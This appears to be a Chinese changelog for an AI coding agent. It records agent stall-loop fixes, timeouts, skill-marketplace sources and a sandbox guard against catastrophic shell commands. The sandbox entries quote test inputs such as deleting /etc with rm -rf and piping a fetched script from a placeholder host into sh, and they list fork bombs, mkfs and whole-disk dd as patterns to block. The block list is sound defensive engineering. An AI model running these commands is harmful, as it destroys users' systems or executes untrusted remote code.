  `GET /repos/chydroid/sinocode/releases/tags/vX.Y.Z`，核对 `draft=false` 与
  6 个资产（含 `SHA256SUMS.txt`）。镜像与 CI 是异步的，404 / 仍是草稿 / 资产数不符
  一律只 Warn 不 Die，避免 Gitee 发布已成功却被 CI 延迟误判为失败；异常时会打印**实际资产名**
  便于直接判断是 CI 只跑完一半还是资产集变了。token 取 `GITHUB_PAT`，兼容 `GITHUB_TOKEN`；
  `-SkipGitHubCheck` 可跳过，`-WhatIf` 下不核对。
- **修掉一个会把同事代码卷进 release 的缺陷**：`Get-ChangedPaths` 是全量
  `git status --porcelain`，其结果既是「待提交改动」清单也是第 6 步的暂存清单；
  多 Agent 共享工作树时（本次工作树就有 17 个他人未提交的 GUI 改动），
  一次发布会把别人的在飞改动一起 commit 并打上 tag，第 1.5 段的 rustfmt 门还会去检查
  别人的 `.rs`。新增 `[string[]]$OnlyPaths`：给了就只提交白名单路径 + 版本同步的确定性产物
  （`Cargo.toml` / `Cargo.lock` / `gui/package.json` / `gui/package-lock.json` /
  `gui/src-tauri/tauri.conf.json` / `README*.md`，这些进不了提交会让 tag 版本号自相矛盾、
  CI 的 `cargo metadata --locked` 直接 101），被排除的文件会 Warn 列出且保持未提交；
  不给参数则完全保持旧行为。`CHANGELOG.md` **不**自动纳入，需调用方显式列入。
- 顺带修正头部文档失真：删掉不存在的 `-SkipBuild` 用法、补齐 `-KeepHistory` /
  `-SkipChecks` / `-SkipGitHubCheck` / `-OnlyPaths` 说明，并把「两侧产物集不同」写成事实：
  Gitee 是本机 GNU 构建的 Windows 两件套 + SHA256SUMS，GitHub 是 CI 跨平台 6 资产。

**验证**：`cargo test -p sinocode-cli --bins updater` 50 passed / 0 failed / 1 ignored；
GUI `cargo test --lib update::` 14 passed / 0 failed；`scripts/check-wiring.ps1`
175 条契约 + 发布链 4 条全部失败 0；`rustfmt --edition 2021` 与
`pwsh` Parser 对 `publish.ps1` 校验通过；`release.yml` YAML 解析通过且 `draft: false`。

## [1.0.650] — 2026-12-12

### 思考等待提示：每 6 秒轮换一条可定制的「等待小贴士」

**功能**：LLM 思考时，除转圈 +「思考中...」外，在右侧空两个字的位置每 6 秒
轮换一条提示（字号比状态文字小一号，默认斜体、深色/高对比淡黄 `#fde68a`、
浅色琥珀 `#b45309`）。内置 100 条 10–25 字提示：提示词技巧 40 条、快捷键 28 条
（逐条对照 `Layout.tsx` / `ChatPanel.tsx` 真实绑定核对）、使用技巧 32 条。

**设置 → 外观**新增「思考等待提示」：
- 开关；来源模式：内置 / 仅我的内容 / 内置 + 我的内容；
- 轮换顺序：随机洗牌（一轮内不重复、跨轮不连号）/ 顺序显示；
- 自定义内容：每行一条，最多 200 行、单条 60 字（考研/托福词汇、名人名言等），
  为空自动回落到内置；
- 字体样式（斜体/常规）与文字颜色（取色器 + 恢复默认），带实时预览与「换一条」。

**实现边界**：轮播计时器放模块级 store（`services/thinkingTips.ts`），而不是
组件 `useState`——等待区由 Virtuoso `components.Footer` 渲染，ChatPanel 每次
重渲染都会传入新的内联函数导致 Footer 重挂；外部 store 保证重挂不重置计时器，
最后一个订阅者卸载时停表并在下次进入思考态时预取新条目。设置存 localStorage
（与 autoFormat / layoutPrefs 同口径），保存时派发事件即时生效；颜色只接受
`#rrggbb`，损坏数据一律回落默认值。

**同批视觉调整**：用户指令框边框 2px→1px、上边距 18px→26px；聊天内容区
用户框与助手侧卡片（工具卡片/系统/错误/警告/审批/提问/变更小结/审查小结）
圆角统一为 `rounded-xl`，与底部指令输入框同规格。

**验证**：GUI 全量单测 793 通过 / 1 跳过（新增 27 条：词库长度、解析去重、
模式回落、洗牌一轮覆盖、顺序循环、设置持久化、6 秒切换、样式与颜色生效）；
`npm run typecheck`、`npm run build` 通过，产物 CSS 含 `thinking-tip`、
`ml-[2rem]` 与浅色主题配色规则。

### 思考强度新增第六档 xhigh（超高）

模型弹出窗口「思考强度」由五档扩为六档：`off / auto / low / medium / high /
xhigh`。xhigh 语义是「模型支持的最高推理档」：期望值取 `ReasoningEffort::Max`，
由 `effective_reasoning_effort` 按 provider/model 阶梯夹取（OpenAI→max、
OpenRouter→xhigh、DeepSeek→max、Anthropic→扩展思考 XHigh 64K 预算、未知网关
保守回退 High），覆盖各家 xhigh/Ultra/Max 命名差异。`get_thinking_strength`
把 REPL/TUI 的 Minimal 归一为 low、Xhigh/Max 归一为 xhigh，回显与写入同口径；
档位悬停文案逐档写明预算与代价，并提示思考空转会自动临时降档。

### 子代理批墙钟 1200s→1800s，父层等待同步放宽

- `SUBAGENT_BATCH_WALL_SECS` 1200s→1800s：全项目审计/重构类批次常在 10 分钟
  以上被墙钟截断，阶段成果虽保全但需重派；父会话工具阶段外层硬闸改为共享常量
  `TOOL_PHASE_WALL_SECS = 8h10m`，编译期护栏改为断言批墙钟仍留 600s 余量。
- `SUBAGENT_BATCH_MAX_WAIT_SECS` 1800s→2100s（批墙钟 + 300s 收口余量），保证
  批次墙钟先生效、已完成 worker 结果能正常回填；单工具独立墙钟 300s→360s。
- 前端 `run_command` / 子代理展示的 running 上限同步（8h+60s、1800s），避免
  正常长任务被误标「已中断」。

## [Unreleased] — 后台在飞不再豁免停滞守卫

### 关闭思考后连续 20 轮原样重复 `run_command`：后台任务豁免把停滞守卫整体废掉

**现象**：2026-12-12 会话 `session_202612121219534900000`（`E:/develop/fastapi-php`，
`extended_thinking.effort_level = none`、`permission_mode = full`）在派出子代理批次
`bf88f8bf-7466-4412-9132-ae700fc5ed6e` 后，主代理从 12:23:26 起连续约 20 轮原样调用
`git status --short; git log --oneline -1`，全程无正文输出，直到用户 12:27:19 手动停止。

**根因**：`run_loop.rs` 用 `has_pending_async_tools()`（即 `!async_tools.is_empty()`）
判定「正在等后台」，只要子代理批次仍在飞就为真：
- 每轮把 `low_output_iterations` / `consecutive_no_content_iterations` 清零；
- 无正文硬停（`consecutive_no_content_iterations >= max_consecutive_no_content_iterations`）
  与只读空转的 `background_pending` 分支同样被这个恒真条件短路。

于是「与等待毫无关系的重复只读命令」全程免检；关闭思考只是让模型不再输出正文，
把原本还能靠正文变化的掩盖去掉，真正失效的是守卫本身。

**修复**：把豁免从「后台有任务」收窄为「本轮真的在等」——
`heuristics::is_background_wait_round`：上一轮全部是等待类轮询
（`check_command` / `read_tool_result` / `job_output` 等 `is_wait_polling_tool`）
或 `run_command` 读 `.sinocode/background/*.log`（兼容 `-Tail N` / 管道后缀）。
`awaiting_background_work`（停滞计数清零）与 `background_pending`（只读空转豁免）
都改为 `background_in_flight && is_background_wait_round(...)`；
「首次写操作」墙钟守卫仍按 `background_in_flight` 豁免（等待长编译/批次是真实工作）。

**验证**：
- `test_background_in_flight_does_not_exempt_non_waiting_repeat_calls`：在飞阻塞批次 +
  12 轮相同 `run_command`，断言 `AgentOutput::Error` 含「未输出实际内容」且迭代数 ≤ 8
  （修复前会跑满上限）。
- `test_background_in_flight_wait_polling_still_exempt_from_no_content_stop`：在飞批次 +
  12 轮 `read_tool_result` 轮询，断言**未**被无正文硬停误杀（保护长编译/长批次场景）。
- 负向验证：把 `awaiting_background_work` 临时改回 `background_in_flight`，
  上面第一条测试立即失败（跑满 mock 队列后以「无响应」收场，始终没有无正文硬停），
  证明该测试确实咬住了这个回归。
- CLI 装配路径回归 `cli_engine_wiring_does_not_exempt_repeat_calls_while_background_in_flight`
  （`sinocode-cli/src/headless.rs`）：切到真实装配入口 `build_engine` + `run_turn`
  —— headless / RPC / TUI 三前端共用该路径，证明修复后无旁路循环。首轮命令
  为跨平台等价形式（Windows `ping -n 301 127.0.0.1` / Unix `ping -c 301 127.0.0.1`）
  带 `timeout_ms: 1000`，经生产路径前台超时移交后台
  （`register_converted_to_background` → `maybe_spawn_background_watch` 注册
  在飞异步任务，与事故会话同形态），随后 13 轮原样
  `git status --short; git log --oneline -1`，断言守卫硬停含「未输出实际内容」
  且 assistant 工具调用轮数 ≤ 8、后台进程确实注册。该用例在 CI 的 `Test` job
  增设独立步骤（`cargo test -p sinocode-cli --bin sinocode cli_engine_wiring_...`），
  覆盖 Ubuntu 与 Windows 两个 runner，使停滞守卫在 Linux cfg 上也有独立可读判定。
- CLI 侧负向验证：把两处豁免临时回退为旧口径（仅看后台在飞），该用例立即失败
  （循环跑满 mock 队列、始终无硬停）；恢复修复后再次通过。跨平台改造后
  Windows 本机与 WSL Ubuntu（`ping -c`）两侧均实测通过。
- `cargo test -p sinocode-core --lib`：2737 passed；`cargo clippy -p sinocode-core
  --all-targets -- -D warnings`、`cargo fmt --all -- --check` 干净；
  `scripts/check-wiring.ps1` 门禁通过（无新增零引用模块）。

## [1.0.649] — 2026-12-12

### run_command 长任务：8 小时执行上限，运行中不再误显示「已中断」

**根因**：① 前端 `markStaleRunningTools` 对未声明 `timeout_ms` 的 `run_command`
沿用 150s 兜底，长构建/科学计算仍在正常执行就被标成「已中断」，用时停止增长；
② 后端前台总时长与空闲看门狗均为 180s，命令被提前移交后台、工具卡片随之结束；
③ 工具阶段外层硬中止 1800s、GUI 外层长工具余量 3h、Agent 无产出超时 3600s
等限制会早于 8 小时截断合法长任务。

**修复**：
- `run_command` 单次执行上限统一为 **28800s（8 小时）**：显式 `timeout_ms`
  超出时钳制到 `28800000ms`；前台 wall、空闲超时、非流式路径、
  `timeout_to_background` 默认窗口同步为 8h；OS 沙箱默认壁钟 120s→8h。
- 工具阶段外层墙钟 1800s→**8h10m**；GUI 外层长工具余量 3h→**8.5h**；
  Agent 无产出滚动超时默认 3600s→**28800s**；设置页命令空闲范围 60–28800。
- 前端 `run_command` 残留 running 兜底 150s→**8h+60s**：终态事件到达前保持
  「运行中」，「已用 Ns」持续增长；`isRunning` 复位阈值 61min→8h05m。
- 旧配置中的历史默认值（空闲 180s / 无产出 3600s）在加载时迁移为 28800，
  仅改内存；用户显式改过的其它值保留。

**边界**：子代理批次仍保留自身 1200s 批墙钟与 300s 单工具墙钟（子代理编排的
独立设计），本次未改动。

**验证**：`scripts/preflight.ps1` 12/12（含 Linux cfg）；GUI typecheck +
762 单测；`sinocode-tools` 执行器 123 + 集成 24；`sinocode-core` 配置 90；
`cargo check -p sinocode-gui`。

### 修复 Pi/DSH「暂无可用市场源」+ 生态入口纠正为真实技能仓库

**根因**：① 存量 `marketplaces.json` 已完成 legacy 迁移后 `load()` 不再触发 `migrate_legacy`，
新生态默认源（DSH/Pi）永远补不进去，设置页生态卡片找不到匹配源即提示「暂无可用市场源」；
② Codex/Pi 入口链接与 fallback 源指向客户端本体仓库（`openai/codex`、`earendil-works/pi`），
不是技能/插件仓库（用户指出）。

**真实技能仓库核实**（git ls-remote + 浅克隆确认结构）：
- Codex：**openai/skills**（main，44 个 `skills/.curated/<name>/SKILL.md`，depth 2 可被
  `collect_skill_dirs` 扫出；Codex 官方 skill-installer 与 DSH 文档均引用此仓）。
- Pi：**badlogic/pi-skills**（main，8 个根目录目录式 `<name>/SKILL.md`；Pi 官方文档
  `docs/skills.md` 唯一引用的技能集合；`earendil-works/pi-skills` 不存在）。
- DSH：无独立市场仓库（官方文档明言不内置索引源），技能就在 harness 仓 `.agents/skills`
  （22 个可扫出）；入口链接改指 `.agents/skills` 子树。

**修复**（`crates/sinocode-plugins/src/marketplace.rs`）：
- 新增 `defaults_version` 字段（旧文件反序列化为 0），`load()` 一次性 `supplement_new_defaults()`
  补齐 Codex/DSH/Pi 源后置为最新；用户删除的源不会被再次加回。
- 新增 `codex_skills()` 默认源（git/main/openai/skills）；`pi_skills()` 改指 badlogic/pi-skills；
  默认源 6→7。`supplement_new_defaults()` 同时纠正早期 fallback 的错误源
  （codex-skills：openai/codex→openai/skills；pi-skills：earendil-works/pi→badlogic/pi-skills），
  按 name+source 去重不产生重复条目。
- `parse_source` 对 openai/skills、badlogic/pi-skills 用规范定义（git/main）；
  `ecosystem()` pi 分支兼容 badlogic/ 与 earendil-works/。
- 前端 `SkillMarketplaceSection.tsx` 生态卡片链接/fallback 源同步为真实技能仓库。

**验证**：`cargo test -p sinocode-plugins --lib marketplace` 54 passed（新增
`test_supplement_corrects_client_repo_sources` 等守卫）；`cargo test -p sinocode-plugins` 全 crate 回归；
`npm run typecheck` 通过；`check-wiring.ps1` 175 条契约 0 失败（新增 `marketplace-defaults-supplement`）。

## [1.0.648] — 2026-12-12

### 多生态技能/插件在线安装（Claude Code / Codex / DeepSeek Harness / Pi）+ 卡片图标

**根因**：`catalog.rs:93` 官方目录被清空（v1.0.625 连接器下架），设置「插件」页只剩空态文案；
市场浏览 UI 仍在 `PluginManager.tsx` 但挂在工具 tab、不在设置页主视线；技能发现只扫 `.sinocode`/`.claude`；
GUI 聊天只有 `/plugins`（开面板）没有 `/plugin install` 真执行。方案与取证见
`docs/skill-install-multi-ecosystem-plan.md`（§6 实施状态）。

**后端**（`crates/sinocode-plugins`）：
- `resolution.rs`/`compat.rs`/`runtime.rs`：`DotDir` 增 `Codex(.codex)`/`Dsh(.dsh)`/`Agents(.agents)`/`Pi(.pi)`，
  发现覆盖目录式 `<name>/SKILL.md` + 生态扁平 `<name>.md`（`compat.rs:1701` flat_ok 判定）；rank 只插入新生态、不重排既有优先级。
- `marketplace.rs`：默认源 4→6（新增 `deepseek_harness()`(git,master)、`pi_skills()`(git,main)）；
  `ecosystem()` 由 source/name 派生（不加持久化字段、避免配置迁移）；无 `marketplace.json` 的 git/local 仓库走
  `synthesize_manifest()` 扫描目录式+扁平技能合成清单；`materialize_flat_skill()` 把扁平 .md 归一化为
  `<name>/SKILL.md` 并接入 local/marketplace 两条安装分支，复用统一 place/校验/回滚。
- 卡片图标：`MarketplaceSkillEntry.icon`（serde default）+ 清单条目透传；`read_skill_meta()` 取 frontmatter
  `icon`/`emoji`/`logo`，合成清单两分支带 icon。

**GUI**：
- 设置「插件/技能」页新增 `SkillMarketplaceSection.tsx`：生态入口卡片（仓库外链+浏览技能）、市场源下拉、搜索、
  结果卡片、一键安装，接入 `PluginSettingsSection.tsx`。图标 `SkillIcon` 三级兜底：URL 图片（onError 回退）→
  emoji/短文本 → 名称哈希取色首字母头像；`usePlugins.ts` 增 `icon: string|null`。
- 聊天 `/plugin`（复用 `plugins` 路由别名）支持 `list|search|marketplace|install`；`install` 解析 `名称@市场`/
  Git URL/`--all`，与 Tauri 命令共用 `install_skill_from_marketplace_impl`/`install_skill_from_git_impl`
  （同一落盘 + `reload_plugin_runtime` 热加载），成功后发 `refresh-plugins` → `ChatPanel.tsx` 桥接为
  window `plugins-changed` 刷新面板。

**边界**：不运行 DSH npm/cordis TS bundle 本体（只安装其 SKILL.md 技能）；Codex 无官方市场（入口链接 + Git 安装）；
不默认开启 `extension-wasm`；Codex prompts→命令映射、自然语言安装 agent 工具化另立项。

**验证**：`cargo test -p sinocode-plugins --lib marketplace` 49 passed；`--test ecosystem_skills` 2 +
`--test market_install_repro` 6 全绿；`cargo test -p sinocode-gui slash` 24 passed（含 4 条新 `/plugin` 守卫测试）；
`cargo check -p sinocode-gui --all-targets` 通过；`npm run typecheck` 通过；`scripts/check-wiring.ps1`
174 条契约 0 失败（新增 chat-plugin-install-marketplace/git、flat-skill-materialize、ecosystem-skill-discovery、
chat-plugin-refresh-bridge 5 条），无新增零引用模块。

## [1.0.647] — 2026-12-11

### 会话占位循环双根因修复（session_202612111714464680002 取证）+ 提示词打磨

详见 `docs/session-analysis-2026-12-11.md`（取证输入
`C:\Users\CY\.sinocode\sessions\session_202612111714464680002.jsonl`）。

#### 1｜`write_file` / `run_subagents_parallel` 提回核心工具集（第一急迫问题）

**根因**：两工具注册在延迟池（`.with_deferred()`），不在模型侧 `tools` 数组；
但 `construct.rs` 把延迟目录并入 `set_available_tools`，`prompt.rs:164` 因此注入
`SUBAGENT_PARALLEL_SECTION` 教模型直调。custom provider 不为缺失名字的 tool 发起
调用 → 15+ 轮 echo 占位（取证索引 15–29）、第二组 5 轮（66–70），0 次延迟工具
调用、0 次 InvalidTool。

**修复**（`registry/mod.rs` + `registry/tests.rs`）：两工具去 `.with_deferred()`
进核心集，提示词教的与工具暴露同表。冻结盘点测试同步（核心 5→7 名、延迟
34→32 名）；字节稳定测试增「两工具不得回归延迟索引」负向断言；
`agent/tests/part2.rs` 空参数闸门注释更新（闸门仍须覆盖全池，防再退化）。

**验证**：`cargo test -p sinocode-tools --lib registry::` 38 passed；
greeting 基线 8876 → 10164（+1288，含 §3 提示词打磨增量），`token_diagnostic.rs`
护栏抬到 10200（有意能力扩展，同 8400→8900 历史先例），
`docs/prompt-slimming-2026-12-09.md` 登记更新段。

#### 2｜沙箱灾难性守卫数据感知（误杀写文档命令 → 二次占位循环）

**根因**：`sandbox/permission.rs` 的 `is_catastrophic_command` 无引号/heredoc
感知，整串 token 扫描；会话里 heredoc/printf 写审计文档正文引用 `rm GNU 长选项
--recursive --force` 被硬拒两次，模型被迫改调不可见的 `write_file` → 第二组占位
循环。tools 层（`search_shell.rs`）2026-12-10 已有数据感知，sandbox 层缺。

**修复**（`sandbox/permission.rs`）：新增扫描区间机制——成对闭合引号内容 +
已闭合 heredoc 正文为「数据」，映射到归一化坐标；`command_contains_pattern` /
`is_root_deletion` / `has_disk_dd` / `has_pipe_to_shell` 全部区间感知；未闭合
引号/heredoc 不产生区间（fail-closed）。真实命令照拦：`rm -rf "/etc"` 目标 token
含引号本身不被完整覆盖、剥引号后精确比较命中；`curl http://x | sh` 照拦而
`echo "curl x | sh"` 不误拦。回归测试 `test_catastrophic_scan_is_data_aware`
（会话两条被误杀命令必须放行 + 9 条真实灾难性命令必须照拦）。

**验证**：`cargo test -p sinocode-sandbox --lib` 120 passed。

#### 3｜提示词打磨（消除诱导反复思考的表述，对照 DSH / ZCode）

- `prompt_sections.rs` 铁律 1：「if any is missing, find the source first」
  （预告式指令，弱模型停在计划层）→「obtain its value in the **same turn**
  (read the file, check state) and make the call — do not defer it or
  re-deliberate」。
- `registry/mod.rs` `deferred_tools_section()`：增补「不要先去找说明或 schema」
  与缺参出口（「错误会列出确切字段名，照报错改参再调」），消除中间态。
- 契约测试 `context/tests.rs` 断言（`Gather all required parameters before
  calling` / `auto-loads the schema`）保持匹配，防退化。

**验证**：`cargo test -p sinocode-core --lib context::tests` 191 passed；
`cargo test -p sinocode-core --test token_diagnostic` passed（9393 ≤ 10200）。

#### 4｜思考强度五档调节入口（GUI / TUI / REPL 三端）

**动机**：此前默认思考强度偏高且无处可调（TUI `/think` 只改
`reasoning_effort_override` 单通道；REPL `/think` 只改 `extended_thinking`
单通道；GUI 无入口）。默认过度思考会加剧「想太多不行动」，需要一个用户
可降档的入口。

**修复**：

- core（`agent/persistence_effort.rs`）：`AgentLoop` 增
  `set_reasoning_effort_override` / `reasoning_effort_override`（生产调用点：
  REPL `set_effort_level` 双通道写入）。
- GUI（`gui/src-tauri` `commands/effort.rs` + `lib.rs` + `ChatPanel.tsx` +
  `e2e/mock-tauri.ts`）：新增 `set_thinking_strength` / `get_thinking_strength`
  命令；模型选择弹出窗**最下一行固定**显示五档（关闭 / 自动 / 低 / 中 / 高）。
  双通道写入：`config.agent.reasoning_effort_override`（OpenAI 系 / 网关走
  `reasoning_effort` 字段）+ `extended_thinking`（Anthropic 系走
  `thinking.budget_tokens`），auto 档清除覆盖回到 `agent_effort_level` 映射。
- REPL（`repl/controls.rs::set_effort_level`）：`/think off|auto|low|medium|high`
  （扩展 `minimal|xhigh|max`）双通道写入本会话 `agent_cfg` + 运行时引擎，
  `/model` 切换重建引擎自动携带；`toggle_thinking`（`/think` 无参）开 = 自动档、
  关 = off。
- TUI（`tui/commands.rs::cmd_think`）：`/think` 增 `off` 别名（→ `Some(None)`
  覆盖），帮助文案对齐五档口径。

**验证**：`cargo check -p sinocode-core -p sinocode-cli -p sinocode-gui`
全绿；`cargo clippy -p ... --all-targets -- -D warnings` 零告警（编译全部测试目标）；
`cd gui && npm run test` 761 passed；`check-wiring.ps1` 169 条契约 + 零引用
棘轮基线 28 不变。

## [1.0.646] — 2026-12-11

### 三类根因修复（占位循环 / 危险命令误拦 / 错误重试误导）+ intent 行点击 + 工作流卫生门禁

#### 1｜占位循环守卫失效（2026-12-10 22:21 会话取证：54 轮 echo-only 不触发低产出守卫）

**根因**：`is_readonly_probe_command` 只认「只读探测」命令，纯 `echo`/`cd`/`Write-Output`
占位轮次被当作「非只读」而**重置**低产出计数，守卫（8/12 提醒、16 硬停）永不触发。

**修复**（`agent/heuristics.rs` + `run_loop.rs`）：

- 纯 echo/cd/Write-Output 段计为 readonly-noop（`any_segment || any_noop`），占位轮次
  计入 `low_output_iterations`；带重定向（`>`/`>>`）的 echo 仍算真实写入，不误伤。
- 系统提示词「想好即当轮行动」：新增「推理中的计划不算进展」铁律、禁 echo 占位、
  探索有界同轮首改、deferred tools 按名直调（首调自动装载 schema）；
  `SUBAGENT_PARALLEL_SECTION` 对齐自动分批语义（一次调用、溢出自动分批，禁自行拆串行）。
  契约测试与 `docs/system-prompt-contract.md` 同步登记。

#### 2｜危险命令认定收窄到灾难性极小范围（tools 与 sandbox 两层同口径）

**根因**：`is_dangerous_impl` 与 sandbox `DANGEROUS_PATTERNS` 把 sudo/chmod/普通 rm/
heredoc 里的 markdown 代码块等日常操作误判为危险，长正文拒绝原因还会污染上下文。

**修复**（`executor/search_shell.rs`、`sandbox/permission.rs`、`agent/hooks_sandbox.rs`）：

- 仅拦灾难性硬底线：根目录/系统目录删除、整盘格式化、mkfs、fork 炸弹、整盘 dd
  （`of=/dev/sdX` 等）、`curl|sh` 类远程脚本管道执行、写裸盘设备；
  sudo/chmod 777/`rm -rf /tmp`/良性命令替换/内联脚本放行。
- 权限模式 full 时 `check_sandbox_for_tool` 不再区分沙箱内外：非灾难性且不在用户
  黑名单即 Allow；灾难性/黑名单仍走审计 Hard。cmdkey 凭据写入硬拒保留。
- heredoc 正文不参与危险判定（闭合 heredoc 剥离正文；未闭合 fail-closed），
  引号/命令替换递归深度上限 3；拒绝原因只取首行截断 160 字符。
- sandbox 默认黑名单移除裸 `dd if=`（误伤日常备份），整盘 dd 由
  `is_catastrophic_command` 精确判定。

#### 3｜错误分类前缀优先（危险拦截不再给「增加超时」类误导重试建议）

**根因**：「危险命令被阻止」的拒绝正文若含「超时/参数」字样，`from_error_message` /
`infer_error_code` 按正文关键词误判为 Timeout/InvalidArgs，重试建议方向性错误。

**修复**：core `ToolErrorClass::from_error_message` 与 tools `infer_error_code` 均把
「危险命令被阻止」前缀**优先**判为 PermissionDenied / `PERMISSION_DENIED`；
`run_command` 危险拦截显式 `failure_with_code(..., "PERMISSION_DENIED")`。带回归测试。

#### 4｜GUI：工具卡片 intent 行点击可展开 + 自定义 tooltip 替代原生 title

**根因**：intent 行用原生 `title` 提示，WebView2 下悬停提示可能吞掉点击；且该行
无 onClick，点击不冒泡到卡片展开逻辑。

**修复**（`chat/message-item.tsx`）：intent 行改 `data-tooltip` + `data-tooltip-long`
（CSS `::after` 带 `pointer-events: none`，不挡点击），加 `onClick` +
`stopPropagation`（防父容器 `accessibleClick` 双触发）调用 `onToggleExpand`。
新增 2 个测试：点击 intent 触发展开回调、点击后展开态显示参数详情（7/7 通过）。

#### 5｜工作流卫生门禁 + Release 工作流修复（2026-12-11 Release 事故）

**根因**：① GitHub Actions Node20 运行时弃用，多个 action 版本过旧；
② `macos-latest` 已切 arm64/M1 且容量受限，Release 的 macOS job
「job was not acquired by Runner」被取消。

**修复**：

- `release.yml`：macOS 两个 target 改 `macos-15-intel`（x86_64 原生构建，
  aarch64 从 Intel 交叉编译，Apple 双架构共用同一 SDK）；checkout v4→v5、
  setup-node v4→v5、upload-artifact v4→v6、download-artifact v4→v8、
  action-gh-release v2→v3。五个升级均经 codeload tarball 核验 action.yml：
  node24 运行时、现用 inputs 全部兼容。
- 新增 `scripts/check-workflows.ps1` 静态门禁：action 最低主版本表、
  node20 例外白名单（arduino/setup-protoc 上游无新版，豁免带理由）、
  release.yml 禁 `macos-latest`（硬失败）+ release job 结构断言
  （needs/download-artifact/path）。接入 CI `workflows` job 与
  `preflight.ps1`（本机跑绿：PASS + 4 条 INFO）。
- `.gitignore` 增 `.tmp-analysis/`（会话取证/上游核验临时产物不入库，
  防 publish 快照误暂存）。

#### 6｜验证

- `37d059af` 提交时：preflight 12 项门禁全绿（宿主+Linux 双 cfg clippy、接线契约
  169 条、零引用棘轮 28/28）；tools lib 838/838、sandbox 119/119、core 靶向 224/224、
  mcp_conformance 1/1、plugins extension-wasm 322 通过。
- 本次复核：三处修复逻辑逐行核对无缺陷；`check-workflows.ps1` 绿；
  gui typecheck 干净；`npm run test` 全量通过；发布走 `publish.ps1` 质量门
  （preflight + workspace lib/bins 测试 + gui 门禁）。

## [1.0.645] — 2026-12-10

### `script` 工具借鉴 Pi codemode：紧凑工具声明 + 工具名容错/定向建议

参考 Pi `packages/codemode`（`declarations.ts` / `identifier.ts` 与 codemode 文档）逐项对照。
审计（§9.54/§9.55）登记的两项实质差距此前未做，本次补齐；核心控制流与安全模型
（回调同一 `ToolExecutor` 审批链、禁嵌套、白名单、多趟重放、store）对照确认已等价或更强，未改动。

#### 1｜缺口①：JSON Schema → 紧凑工具声明（新增 `script/declarations.rs`）

- 移植 `schemaToType`：const/enum/anyOf/oneOf/allOf、type 数组、`Array<T>`/元组、对象按名排序与
  `required ?`、`additionalProperties` 索引签名、属性描述与约束标签（`@integer @minimum … @default
  @deprecated`）、draft-04 布尔 `exclusiveMinimum/Maximum` 折算、anyOf/oneOf 非 null 分支约束合并。
- 本地 `$ref`（`#`、`#/$defs/...`、`#/definitions/...`）URI 解码 + JSON Pointer 转义
  （`~1`→`/`、`~0`→`~`），环保护 + 32 次展开上限；远端/缺失 → `unknown`。
- 超过 16000 字符先去约束标签重渲染，仍超 → `unknown`（Pi 同口径）。
- `tools.describe(name)` **新增** `declaration` 字段：`name(args: <type>): string;`——本项目工具
  无 output schema，脚本经 `tools.result(i)` 读到的就是文本，输出类型如实恒为 `string`；
  `name/description/parameters` 保留，纯增量不破坏既有脚本。
- 生产接线：`bridge.rs::describe` → `declarations::render_tool_signature`（接线契约通过）。

#### 2｜缺口②：工具名大小写/标点容错 + 拒绝时定向建议

- `ScriptTools::record` / `describe` 统一走 `resolve_tool_name`：精确命中优先；否则归一化
  （小写 + 仅 ASCII 字母数字）后**恰好一个**目录条目匹配才替换（`Read_File`/`file-read` →
  `file_read`）；0 个或多个匹配保留原名，交给宿主拒绝。解析目标只来自 `build_tool_catalog`
  （已按 `is_tool_allowed` 过滤），不会解析到隐藏工具或调用方白名单外工具；
  `script`→`script` 仍被递归防护拒绝。
- 同参去重键改用规范名：跨写法幂等（不同拼写 + 同参数只登记/执行一次）。
- `host.rs::run_pending_calls` 白名单拒绝分支复用 `executor::format_tool_suggestion`
  （懒构造一次候选），拒绝文案追加「你是否想调用: …？」；原文案前缀不变，既有断言不破。

#### 3｜验证

- 新增 12 个 `declarations` 单测 + 5 个 bridge 容错/声明测试 + 2 个 host 端到端测试。
- 变异测试：临时禁用 `resolve_tool_name` → 3 个 bridge 用例变红；写死声明输出类型 →
  1 个签名用例变红；恢复后全绿。
- `cargo test -p sinocode-tools`（`script` 181 项）全绿；`pwsh ./scripts/preflight.ps1` 首轮
  仅文档链接因注释引用 Pi 的 codemode 文档路径（本仓库无此文件）失败，改写表述后
  `check-docs.ps1` 通过；workspace clippy `-D warnings`、extension-wasm、Linux cfg、
  接线/零引用棘轮均通过。

#### 4｜有意不做（如实登记，勿重复立项）

- `models.*` / `image()` / `console` / `exit`：Pi 的输出协议依赖 QuickJS worker 池与 LLM 之外的
  模型通道；本项目 rhai + `sink.text` 已覆盖脚本输出需求（S6 已把假承诺改为如实文案）。
- 会话级 `store` 隔离：`script/store.rs:78-81` 已登记为独立设计项（分支/会话事件流模型不同）。
- BM25 检索 / `api()` 运行时类型查询：本项目 `search` 加权打分与 `describe` 已覆盖；
  改动态检索会动 prompt cache（规则 §6）。

## [1.0.644] — 2026-12-10

### 近期修复复核 + 定时任务 cron 标准化 / 提供商统一 / 工具意图显示 / 任务栏动画

#### 1｜复核结论（近 2 次提交 + 未提交改动）

- `327db8ca`（会话名 27 汉字 / 52 字母、首轮改名提前到第一次迭代结束）：三端口径一致
  （core `truncate_title` 权重预算 27×52=1404、CLI interactive/repl/tui、server `chat.rs`、
  Tauri `chat.rs` `current==1` 边界 + AtomicBool 去重、GUI `sessionTitle.ts`），
  `title_is_auto` 兼容旧 take(50)/take(48)+… 形态。无问题。
- `e51b8759`（仪表盘 `z-[55]` 整体盖过 Toast `fixed z-50` 容器）：堆叠上下文处理正确，带测试。无问题。
- 未提交改动接线核实：scheduler 写锁/cron、custom_anthropic 路由、tool_intent、
  taskbar_activity、FileTree 跨窗口、Settings 统一均有真实生产调用点（见下）。

#### 2｜修复：Settings `needsKey` 遗漏 `custom_anthropic`（本次唯一确认缺陷）

**根因**：新增 `custom_anthropic` 类型未列入 `needsKey`（`Settings.tsx:1711`）。编辑该类提供商
且 API Key 留空时（原密钥不回传前端，v1.0.489 安全口径），`shouldTest=true` → 空钥
`test_connection` → Anthropic 端点 401 → 保存被挡，用户无法在不重输密钥的情况下编辑。

**修复**：`needsKey` 增列 `"custom_anthropic"`（与内置 `anthropic` 同口径，编辑留空密钥跳过探活）；
`Settings.providerUnified.test.ts` 补静态断言防回归。

#### 3｜定时任务：cron 标准语义 + 跨进程任务表写锁

- 星期字段 0/7=周日（`num_days_from_sunday`），7→0 归一排序去重；日与星期同时受限时按标准
  cron 取 OR（旧 AND 语义永不触发）。
- `next_run` 搜索窗口 366 天 → 4 年（覆盖 2 月 29 闰日调度）；`add_cron_task` 拒绝不可达表达式
  （如 2 月 30 日），不再挂「永不触发却以为已安排」的任务。
